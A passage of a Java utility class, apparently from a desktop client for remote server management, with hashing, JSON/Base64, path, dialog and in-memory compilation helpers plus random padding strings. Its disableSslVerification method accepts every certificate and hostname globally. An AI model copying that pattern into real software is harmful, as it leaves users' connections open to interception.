        for (byte b : str.getBytes()) {
            out.writeByte(b);
            out.writeByte(0);
        }
        if (type == 1) {
            out.writeChar(0);
        }
        return buf.toByteArray();
    }

    /**
     * 处理 mergeBytes 业务逻辑。
     *
     * @param a a 参数
     * @param b b 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] mergeBytes(byte[] a, byte[] b) throws Exception {
        ByteArrayOutputStream output = new ByteArrayOutputStream();
        output.write(a);
        output.write(b);
        return output.toByteArray();
    }

    /**
     * 处理 entity2jsonObject 业务逻辑。
     *
     * @param entity entity 参数
     * @return 处理后的结果数据
     */
    public static JSONObject entity2jsonObject(Object entity) {
        JSONObject jsonObject = new JSONObject();
        for (Field field : entity.getClass().getDeclaredFields()) {
            try {
                String name = field.getName();
                String value = field.get(entity).toString();
                jsonObject.put(name, value);
            } catch (IllegalAccessException e) {
                e.printStackTrace();
            }
        }
        return jsonObject;
    }

    /**
     * 获取 getPercent 相关数据或状态。
     *
     * @param small small 参数
     * @param big big 参数
     * @return 处理后的结果数据
     */
    public static String getPercent(int small, int big) {
        NumberFormat numberFormat = NumberFormat.getInstance();
        numberFormat.setMaximumFractionDigits(2);
        String result = numberFormat.format((small / big) * 100.0f) + FXMLLoader.RESOURCE_KEY_PREFIX;
        return result;
    }

    /**
     * 获取 getClassFromSourceCode 相关数据或状态。
     *
     * @param sourceCode sourceCode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getClassFromSourceCode(String sourceCode) throws Exception {
        return Run.getClassFromSourceCode(sourceCode);
    }

    /**
     * 获取 getSelfPath 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static String getSelfPath() throws Exception {
        File codeSource = new File(Utils.class.getProtectionDomain().getCodeSource().getLocation().toURI());
        File currentDirectory = codeSource.isDirectory() ? codeSource.getCanonicalFile() : codeSource.getParentFile().getCanonicalFile();
        File candidateDirectory = currentDirectory;
        while (candidateDirectory != null) {
            if (isApplicationRoot(candidateDirectory)) {
                return candidateDirectory.getCanonicalPath();
            }
            candidateDirectory = candidateDirectory.getParentFile();
        }
        return currentDirectory.getCanonicalPath();
    }

    /**
     * 获取 getSelfPath 相关数据或状态。
     *
     * @param coding coding 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static String getSelfPath(String coding) throws Exception {
        return getSelfPath();
    }

    /**
     * 判断 isApplicationRoot 相关数据或状态。
     *
     * @param directory directory 参数
     * @return 处理后的结果数据
     */
    private static boolean isApplicationRoot(File directory) {
        return new File(directory, "data.db").isFile() || (new File(directory, "Plugins").isDirectory() && new File(directory, "offline").isDirectory() && new File(directory, "server").isDirectory());
    }

    /**
     * 获取 getSelfJarPath 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static String getSelfJarPath() throws Exception {
        String currentPath = Utils.class.getProtectionDomain().getCodeSource().getLocation().getPath().toString();
        if (System.getProperty("os.name").toLowerCase().indexOf("windows") >= 0 && currentPath.startsWith("/")) {
            currentPath = currentPath.substring(1);
        }
        return currentPath;
    }

    /**
     * 处理 json2Obj 业务逻辑。
     *
     * @param jsonObject jsonObject 参数
     * @param cls cls 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static <T> T json2Obj(JSONObject jsonObject, Class cls) throws Exception {
        T t = (T) cls.newInstance();
        for (Field field : cls.getDeclaredFields()) {
            try {
                String name = field.getName();
                cls.getMethod(AppConstants.SETTER_PREFIX + name.substring(0, 1).toUpperCase() + name.substring(1), String.class).invoke(t, jsonObject.get(name).toString());
            } catch (Exception e) {
            }
        }
        return t;
    }

    /**
     * 获取 getMD5 相关数据或状态。
     *
     * @param input input 参数
     * @return 处理后的结果数据
     * @throws NoSuchAlgorithmException 调用过程中发生业务处理异常时抛出
     */
    public static String getMD5(String input) throws NoSuchAlgorithmException {
        if (input == null || input.length() == 0) {
            return null;
        }
        MessageDigest md5 = MessageDigest.getInstance(AppConstants.MD5_ALGORITHM);
        md5.update(input.getBytes());
        byte[] byteArray = md5.digest();
        StringBuilder sb = new StringBuilder();
        for (byte b : byteArray) {
            sb.append(String.format("%02x", Byte.valueOf(b)));
        }
        return sb.toString().substring(0, 16);
    }

    /**
     * 获取 getMD5 相关数据或状态。
     *
     * @param input input 参数
     * @return 处理后的结果数据
     * @throws NoSuchAlgorithmException 调用过程中发生业务处理异常时抛出
     */
    public static String getMD5(byte[] input) throws NoSuchAlgorithmException {
        if (input == null || input.length == 0) {
            return null;
        }
        MessageDigest md5 = MessageDigest.getInstance(AppConstants.MD5_ALGORITHM);
        md5.update(input);
        byte[] byteArray = md5.digest();
        StringBuilder sb = new StringBuilder();
        for (byte b : byteArray) {
            sb.append(String.format("%02x", Byte.valueOf(b)));
        }
        return sb.toString().substring(0, 16);
    }

    /**
     * 获取 getFileMD5 相关数据或状态。
     *
     * @param filePath filePath 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static String getFileMD5(String filePath) throws Exception {
        byte[] input = getFileData(filePath);
        if (input == null || input.length == 0) {
            return null;
        }
        MessageDigest md5 = MessageDigest.getInstance(AppConstants.MD5_ALGORITHM);
        md5.update(input);
        byte[] byteArray = md5.digest();
        StringBuilder sb = new StringBuilder();
        for (byte b : byteArray) {
            sb.append(String.format("%02x", Byte.valueOf(b)));
        }
        return sb.substring(0, 16);
    }

    /**
     * 处理 main 业务逻辑。
     *
     * @param args args 参数
     */
    public static void main(String[] args) {
        try {
            getClassFromSourceCode("package com.feishu.client.utils;public class Hello{    public String sayHello (String name) {return \"Hello,\" + name + \"!\";}}");
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    /**
     * 封装MyJava文件对象相关逻辑。
     */
    public static class MyJavaFileObject extends SimpleJavaFileObject {
        private String source;
        private ByteArrayOutputStream outPutStream;

        public MyJavaFileObject(String name, String source) {
            super(URI.create("String:///" + name + JavaFileObject.Kind.SOURCE.extension), JavaFileObject.Kind.SOURCE);
            this.source = source;
        }

        public MyJavaFileObject(String name, JavaFileObject.Kind kind) {
            super(URI.create("String:///" + name + kind.extension), kind);
            this.source = null;
        }

        /**
         * 获取 getCharContent 相关数据或状态。
         *
         * @param ignoreEncodingErrors ignoreEncodingErrors 参数
         * @return 处理后的结果数据
         */
        public CharSequence getCharContent(boolean ignoreEncodingErrors) {
            if (this.source == null) {
                throw new IllegalArgumentException("source == null");
            }
            return this.source;
        }

        /**
         * 打开 openOutputStream 相关数据或状态。
         *
         * @return 处理后的结果数据
         * @throws IOException 调用过程中发生业务处理异常时抛出
         */
        public OutputStream openOutputStream() throws IOException {
            this.outPutStream = new ByteArrayOutputStream();
            return this.outPutStream;
        }

        /**
         * 获取 getCompiledBytes 相关数据或状态。
         *
         * @return 处理后的结果数据
         */
        public byte[] getCompiledBytes() {
            return this.outPutStream.toByteArray();
        }
    }

    /**
     * 封装MySSLSocketFactory相关逻辑。
     */
    private static class MySSLSocketFactory extends SSLSocketFactory {
        private SSLSocketFactory sf;
        private String[] enabledCiphers;

        private MySSLSocketFactory(SSLSocketFactory sf, String[] enabledCiphers) {
            this.sf = null;
            this.enabledCiphers = null;
            this.sf = sf;
            this.enabledCiphers = enabledCiphers;
        }

        /**
         * 获取 getSocketWithEnabledCiphers 相关数据或状态。
         *
         * @param socket socket 参数
         * @return 处理后的结果数据
         */
        private Socket getSocketWithEnabledCiphers(Socket socket) {
            if (this.enabledCiphers != null && socket != null && (socket instanceof SSLSocket)) {
                ((SSLSocket) socket).setEnabledCipherSuites(this.enabledCiphers);
            }
            return socket;
        }

        /**
         * 创建 createSocket 相关数据或状态。
         *
         * @param s s 参数
         * @param host host 参数
         * @param port port 参数
         * @param autoClose autoClose 参数
         * @return 处理后的结果数据
         * @throws IOException 调用过程中发生业务处理异常时抛出
         */
        @Override // javax.net.ssl.SSLSocketFactory
        public Socket createSocket(Socket s, String host, int port, boolean autoClose) throws IOException {
            return getSocketWithEnabledCiphers(this.sf.createSocket(s, host, port, autoClose));
        }

        /**
         * 获取 getDefaultCipherSuites 相关数据或状态。
         *
         * @return 处理后的结果数据
         */
        @Override // javax.net.ssl.SSLSocketFactory
        public String[] getDefaultCipherSuites() {
            return this.sf.getDefaultCipherSuites();
        }

        /**
         * 获取 getSupportedCipherSuites 相关数据或状态。
         *
         * @return 处理后的结果数据
         */
        @Override // javax.net.ssl.SSLSocketFactory
        public String[] getSupportedCipherSuites() {
            if (this.enabledCiphers == null) {
                return this.sf.getSupportedCipherSuites();
            }
            return this.enabledCiphers;
        }

        /**
         * 创建 createSocket 相关数据或状态。
         *
         * @param host host 参数
         * @param port port 参数
         * @return 处理后的结果数据
         * @throws IOException 调用过程中发生业务处理异常时抛出
         */
        @Override // javax.net.SocketFactory
        public Socket createSocket(String host, int port) throws IOException {
            return getSocketWithEnabledCiphers(this.sf.createSocket(host, port));
        }

        /**
         * 创建 createSocket 相关数据或状态。
         *
         * @param address address 参数
         * @param port port 参数
         * @return 处理后的结果数据
         * @throws IOException 调用过程中发生业务处理异常时抛出
         */
        @Override // javax.net.SocketFactory
        public Socket createSocket(InetAddress address, int port) throws IOException {
            return getSocketWithEnabledCiphers(this.sf.createSocket(address, port));
        }

        /**
         * 创建 createSocket 相关数据或状态。
         *
         * @param host host 参数
         * @param port port 参数
         * @param localAddress localAddress 参数
         * @param localPort localPort 参数
         * @return 处理后的结果数据
         * @throws IOException 调用过程中发生业务处理异常时抛出
         */
        @Override // javax.net.SocketFactory
        public Socket createSocket(String host, int port, InetAddress localAddress, int localPort) throws IOException {
            return getSocketWithEnabledCiphers(this.sf.createSocket(host, port, localAddress, localPort));
        }

        /**
         * 创建 createSocket 相关数据或状态。
         *
         * @param address address 参数
         * @param port port 参数
         * @param localaddress localaddress 参数
         * @param localport localport 参数
         * @return 处理后的结果数据
         * @throws IOException 调用过程中发生业务处理异常时抛出
         */
        @Override // javax.net.SocketFactory
        public Socket createSocket(InetAddress address, int port, InetAddress localaddress, int localport) throws IOException {
            return getSocketWithEnabledCiphers(this.sf.createSocket(address, port, localaddress, localport));
        }
    }

    /**
     * 处理 disableSslVerification 业务逻辑。
     *
     */
    public static void disableSslVerification() {
        try {
            TrustManager[] trustAllCerts = {new X509TrustManager() {
                @Override // javax.net.ssl.X509TrustManager
                public X509Certificate[] getAcceptedIssuers() {
                    return null;
                }

                /**
                 * 检查 checkClientTrusted 相关数据或状态。
                 *
                 * @param certs certs 参数
                 * @param authType authType 参数
                 */
                @Override // javax.net.ssl.X509TrustManager
                public void checkClientTrusted(X509Certificate[] certs, String authType) {
                }

                /**
                 * 检查 checkServerTrusted 相关数据或状态。
                 *
                 * @param certs certs 参数
                 * @param authType authType 参数
                 */
                @Override // javax.net.ssl.X509TrustManager
                public void checkServerTrusted(X509Certificate[] certs, String authType) {
                }
            }};
            SSLContext sc = SSLContext.getInstance("SSL");
            sc.init(null, trustAllCerts, new SecureRandom());
            List<String> cipherSuites = new ArrayList<>();
            for (String cipher : sc.getSupportedSSLParameters().getCipherSuites()) {
                if (cipher.indexOf("_DHE_") < 0 && cipher.indexOf("_DH_") < 0) {
                    cipherSuites.add(cipher);
                }
            }
            HttpsURLConnection.setDefaultSSLSocketFactory(new MySSLSocketFactory(sc.getSocketFactory(), (String[]) cipherSuites.toArray(new String[0])));
            HostnameVerifier allHostsValid = new HostnameVerifier() {
                /**
                 * 处理 verify 业务逻辑。
                 *
                 * @param hostname hostname 参数
                 * @param session session 参数
                 * @return 处理后的结果数据
                 */
                @Override // javax.net.ssl.HostnameVerifier
                public boolean verify(String hostname, SSLSession session) {
                    return true;
                }
            };
            HttpsURLConnection.setDefaultHostnameVerifier(allHostsValid);
        } catch (KeyManagementException e) {
            e.printStackTrace();
        } catch (NoSuchAlgorithmException e2) {
            e2.printStackTrace();
        }
    }

    /**
     * 封装MyJava文件管理器相关逻辑。
     */
    public static class MyJavaFileManager extends ForwardingJavaFileManager<JavaFileManager> {
        protected MyJavaFileManager(JavaFileManager fileManager) {
            super(fileManager);
        }

        /**
         * 获取 getJavaFileForInput 相关数据或状态。
         *
         * @param location location 参数
         * @param className className 参数
         * @param kind kind 参数
         * @return 处理后的结果数据
         * @throws IOException 调用过程中发生业务处理异常时抛出
         */
        public JavaFileObject getJavaFileForInput(JavaFileManager.Location location, String className, JavaFileObject.Kind kind) throws IOException {
            JavaFileObject javaFileObject = (JavaFileObject) Utils.fileObjects.get(className);
            if (javaFileObject == null) {
                super.getJavaFileForInput(location, className, kind);
            }
            return javaFileObject;
        }

        /**
         * 获取 getJavaFileForOutput 相关数据或状态。
         *
         * @param location location 参数
         * @param qualifiedClassName qualifiedClassName 参数
         * @param kind kind 参数
         * @param sibling sibling 参数
         * @return 处理后的结果数据
         * @throws IOException 调用过程中发生业务处理异常时抛出
         */
        public JavaFileObject getJavaFileForOutput(JavaFileManager.Location location, String qualifiedClassName, JavaFileObject.Kind kind, FileObject sibling) throws IOException {
            MyJavaFileObject myJavaFileObject = new MyJavaFileObject(qualifiedClassName, kind);
            Utils.fileObjects.put(qualifiedClassName, myJavaFileObject);
            return myJavaFileObject;
        }
    }

    /**
     * 处理 jsonToMap 业务逻辑。
     *
     * @param obj obj 参数
     * @return 处理后的结果数据
     */
    public static Map<String, String> jsonToMap(JSONObject obj) {
        Map<String, String> result = new HashMap<>();
        for (String key : obj.keySet()) {
            result.put(key, (String) obj.get(key));
        }
        return result;
    }

    /**
     * 获取 getCurrentDate 相关数据或状态。
     *
     * @return 处理后的结果数据
     */
    public static Timestamp getCurrentDate() {
        return new Timestamp(System.currentTimeMillis());
    }

    /**
     * 处理 stringToTimestamp 业务逻辑。
     *
     * @param timeString timeString 参数
     * @return 处理后的结果数据
     */
    public static Timestamp stringToTimestamp(String timeString) {
        Timestamp timestamp = null;
        try {
            SimpleDateFormat dateFormat = new SimpleDateFormat("yyyy-MM-dd hh:mm:ss.SSS");
            Date parsedDate = dateFormat.parse(timeString);
            timestamp = new Timestamp(parsedDate.getTime());
        } catch (Exception e) {
        }
        return timestamp;
    }

    /**
     * 获取 getRandomString 相关数据或状态。
     *
     * @param length length 参数
     * @return 处理后的结果数据
     */
    public static String getRandomString(int length) {
        Random random = new Random();
        StringBuffer sb = new StringBuffer();
        for (int i = 0; i < length; i++) {
            int number = random.nextInt(62);
            sb.append("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789".charAt(number));
        }
        return sb.toString();
    }

    /**
     * 获取 getRandomAlpha 相关数据或状态。
     *
     * @param length length 参数
     * @return 处理后的结果数据
     */
    public static String getRandomAlpha(int length) {
        Random random = new Random();
        StringBuffer sb = new StringBuffer();
        for (int i = 0; i < length; i++) {
            int number = random.nextInt(52);
            sb.append("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ".charAt(number));
        }
        return sb.toString();
    }

    /**
     * 获取 getWhatever 相关数据或状态。
     *
     * @return 处理后的结果数据
     */
    public static String getWhatever() {
        int randStringLength = new SecureRandom().nextInt(3000);
        String randString = getRandomString(randStringLength);
        return randString;
    }

    /**
     * 处理 matchData 业务逻辑。
     *
     * @param srcData srcData 参数
     * @param dataToFind dataToFind 参数
     * @return 处理后的结果数据
     */
    public static int matchData(byte[] srcData, byte[] dataToFind) {
        int iDataLen = srcData.length;
        int iDataToFindLen = dataToFind.length;
        int iMatchDataCntr = 0;
        for (int i = 0; i < iDataLen; i++) {
            if (srcData[i] == dataToFind[iMatchDataCntr]) {
                iMatchDataCntr++;
            } else if (srcData[i] == dataToFind[0]) {
                iMatchDataCntr = 1;
            } else {
                iMatchDataCntr = 0;
            }
            if (iMatchDataCntr == iDataToFindLen) {
                return (i - dataToFind.length) + 1;
            }
        }
        return -1;
    }

    /**
     * 处理 formatPath 业务逻辑。
     *
     * @param path path 参数
     * @return 处理后的结果数据
     */
    public static String formatPath(String path) {
        if (path.indexOf(FXMLLoader.ESCAPE_PREFIX) > 0) {
            path = path.replaceAll("\\\\", "/");
        }
        if (path.endsWith(":")) {
            path = path + "/";
        }
        if (!path.endsWith("/")) {
            path = path + "/";
        }
        if (isWindowsPath(path)) {
            path = path.substring(0, 1).toUpperCase() + path.substring(1);
        }
        return path;
    }

    /**
     * 判断 isWindowsPath 相关数据或状态。
     *
     * @param path path 参数
     * @return 处理后的结果数据
     */
    public static boolean isWindowsPath(String path) {
        if (path.length() > 1 && path.substring(0, 2).matches("^[a-zA-Z]:")) {
            return true;
        }
        return false;
    }

    /**
     * 获取 getRootPath 相关数据或状态。
     *
     * @param path path 参数
     * @return 处理后的结果数据
     */
    public static String getRootPath(String path) {
        String rootPath = "/";
        if (isWindowsPath(path)) {
            rootPath = formatPath(path.substring(0, 2));
        }
        return rootPath;
    }

    /**
     * 获取 getContextPath 相关数据或状态。
     *
     * @param url url 参数
     * @return 处理后的结果数据
     */
    public static String getContextPath(String url) {
        String result = "/";
        try {
            URI u = new URI(url);
            String path = u.normalize().getPath();
            if (path.startsWith("/")) {
                path = path.substring(1);
            }
            int pos = path.indexOf("/");
            if (pos > 0) {
                result = "/" + path.substring(0, pos + 1);
            }
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 判断 isWindows 相关数据或状态。
     *
     * @param basicInfoMap basicInfoMap 参数
     * @return 处理后的结果数据
     */
    public static boolean isWindows(Map<String, String> basicInfoMap) {
        String osInfo = basicInfoMap.get("osInfo");
        if (osInfo.indexOf("windows") >= 0 || osInfo.indexOf("winnt") >= 0) {
            return true;
        }
        return false;
    }

    /**
     * 获取 getOSType 相关数据或状态。
     *
     * @param osInfo osInfo 参数
     * @return 处理后的结果数据
     */
    public static int getOSType(String osInfo) {
        int osType = -1;
        if (osInfo.indexOf("windows") >= 0 || osInfo.indexOf("winnt") >= 0) {
            osType = com.feishu.client.core.Constants.OS_TYPE_WINDOWS;
        } else if (osInfo.indexOf("linux") >= 0) {
            osType = com.feishu.client.core.Constants.OS_TYPE_LINUX;
        } else if (osInfo.indexOf("mac") >= 0) {
            osType = com.feishu.client.core.Constants.OS_TYPE_MAC;
        }
        return osType;
    }

    /**
     * 处理 showErrorMessage 业务逻辑。
     *
     * @param title title 参数
     * @param msg msg 参数
     */
    public static void showErrorMessage(String title, String msg) {
        Alert alert = getAlert(Alert.AlertType.ERROR);
        alert.setTitle(title);
        alert.setHeaderText("");
        alert.setContentText(msg);
        alert.show();
    }

    /**
     * 处理 showInfoMessage 业务逻辑。
     *
     * @param title title 参数
     * @param msg msg 参数
     */
    public static void showInfoMessage(String title, String msg) {
        Alert alert = getAlert(Alert.AlertType.INFORMATION);
        alert.setTitle(title);
        alert.setHeaderText("");
        alert.setContentText(msg);
        alert.show();
    }

    /**
     * 处理 showConfirmMessage 业务逻辑。
     *
     * @param title title 参数
     * @param msg msg 参数
     * @return 处理后的结果数据
     */
    public static Optional<ButtonType> showConfirmMessage(String title, String msg) {
        Alert confirmDialog = getAlert(Alert.AlertType.CONFIRMATION);
        confirmDialog.setResizable(true);
        confirmDialog.setHeaderText("");
        confirmDialog.setTitle(title);
        confirmDialog.setContentText(msg);
        Optional<ButtonType> result = confirmDialog.showAndWait();
        return result;
    }

    /**
     * 处理 showInputBox 业务逻辑。
     *
     * @param title title 参数
     * @param header header 参数
     * @param inputLabel inputLabel 参数
     * @param defaultValue defaultValue 参数
     * @return 处理后的结果数据
     */
    public static String showInputBox(String title, String header, String inputLabel, String defaultValue) {
        Alert alert = new Alert(Alert.AlertType.INFORMATION);
        Window window = alert.getDialogPane().getScene().getWindow();
        window.setOnCloseRequest(event -> {
            window.hide();
        });
        alert.setTitle(title);
        alert.setHeaderText(header);
        TextField inputText = new TextField(defaultValue);
        GridPane inputPane = new GridPane();
        inputPane.setMaxWidth(Double.MAX_VALUE);
        inputPane.add(new Label(inputLabel), 0, 0);
        inputPane.add(inputText, 1, 0);
        inputPane.setHgap(20.0d);
        alert.getDialogPane().setContent(inputPane);
        alert.setResult(null);
        Optional<ButtonType> result = alert.showAndWait();
        if (result.isPresent()) {
            String inputValue = inputText.getText().trim();
            return inputValue;
        }
        return null;
    }

    /**
     * 获取 getOrDefault 相关数据或状态。
     *
     * @param obj obj 参数
     * @param key key 参数
     * @param type type 参数
     * @return 处理后的结果数据
     */
    public static String getOrDefault(JSONObject obj, String key, Class type) {
        String result = "";
        if (obj.has(key)) {
            result = obj.get(key).toString();
        } else if (type == String.class) {
            result = "";
        } else if (type == Integer.TYPE) {
            result = "0";
        }
        return result;
    }

    /**
     * 获取 getBaseUrl 相关数据或状态。
     *
     * @param urlStr urlStr 参数
     * @return 处理后的结果数据
     */
    public static String getBaseUrl(String urlStr) {
        String result = urlStr;
        try {
            URL url = new URL(urlStr);
            int port = url.getPort();
            if (port == -1) {
                result = url.getProtocol() + "://" + url.getHost();
            } else {
                result = url.getProtocol() + "://" + url.getHost() + ":" + url.getPort();
            }
        } catch (MalformedURLException e) {
            e.printStackTrace();
        }
        return result;
    }

    /**
     * 处理 replaceBytes 业务逻辑。
     *
     * @param src src 参数
     * @param find find 参数
     * @param replace replace 参数
     * @return 处理后的结果数据
     */
    public static byte[] replaceBytes(byte[] src, byte[] find, byte[] replace) {
        String replaced = cutBrackets(Arrays.toString(src)).replace(cutBrackets(Arrays.toString(find)), cutBrackets(Arrays.toString(replace)));
        return (byte[]) Arrays.stream(replaced.split(", ")).map(Byte::valueOf).collect(toByteArray());
    }

    /**
     * 处理 cutBrackets 业务逻辑。
     *
     * @param s s 参数
     * @return 处理后的结果数据
     */
    private static String cutBrackets(String s) {
        return s.substring(1, s.length() - 1);
    }

    /**
     * 处理 toByteArray 业务逻辑。
     *
     * @return 处理后的结果数据
     */
    private static Collector<Byte, ?, byte[]> toByteArray() {
        return Collector.of(ByteArrayOutputStream::new, (v0, v1) -> {
            v0.write(v1);
        }, (baos1, baos2) -> {
            try {
                baos2.writeTo(baos1);
                return baos1;
            } catch (IOException e) {
                throw new UncheckedIOException(e);
            }
        }, (v0) -> {
            return v0.toByteArray();
        }, new Collector.Characteristics[0]);
    }

    /**
     * 处理 JsonAndDecode 业务逻辑。
     *
     * @param jsonStr jsonStr 参数
     * @return 处理后的结果数据
     */
    public static JSONObject JsonAndDecode(String jsonStr) {
        JSONObject jsonObject = new JSONObject(jsonStr);
        for (String key : jsonObject.keySet()) {
            jsonObject.put(key, new String(Base64.getDecoder().decode(jsonObject.getString(key))));
        }
        return jsonObject;
    }

    /**
     * 解码 DecodeJsonObj 相关数据或状态。
     *
     * @param jsonObj jsonObj 参数
     * @return 处理后的结果数据
     */
    public static JSONObject DecodeJsonObj(JSONObject jsonObj) {
        for (String key : jsonObj.keySet()) {
            jsonObj.put(key, new String(Base64.getDecoder().decode(jsonObj.getString(key))));
        }
        return jsonObj;
    }

    /**
     * 处理 appendArray 业务逻辑。
     *
     * @param tArr tArr 参数
     * @param t t 参数
     * @return 处理后的结果数据
     */
    public static <T> T[] appendArray(T[] tArr, T t) {
        int length = tArr.length;
        T[] tArr2 = (T[]) Arrays.copyOf(tArr, tArr.length + 1);
        tArr2[length] = t;
        return tArr2;
    }

    /**
     * 解码 DecodeAndJson 相关数据或状态。
     *
     * @param jsonStr jsonStr 参数
     * @return 处理后的结果数据
     */
    public static JSONObject DecodeAndJson(String jsonStr) {
        String decodedJson = new String(Base64.getDecoder().decode(jsonStr));
        JSONObject jsonObject = new JSONObject(decodedJson);
        return jsonObject;
    }

    /**
     * 获取 getLastOfList 相关数据或状态。
     *
     * @param list list 参数
     * @return 处理后的结果数据
     */
    public static Object getLastOfList(List list) {
        int size = list.size();
        return list.get(size - 1);
    }

    /**
     * 获取 getUrlPort 相关数据或状态。
     *
     * @param url url 参数
     * @return 处理后的结果数据
     */
    public static int getUrlPort(URL url) {
        int port = url.getPort();
        if (port == -1) {
            port = url.getDefaultPort();
        }
        return port;
    }
}
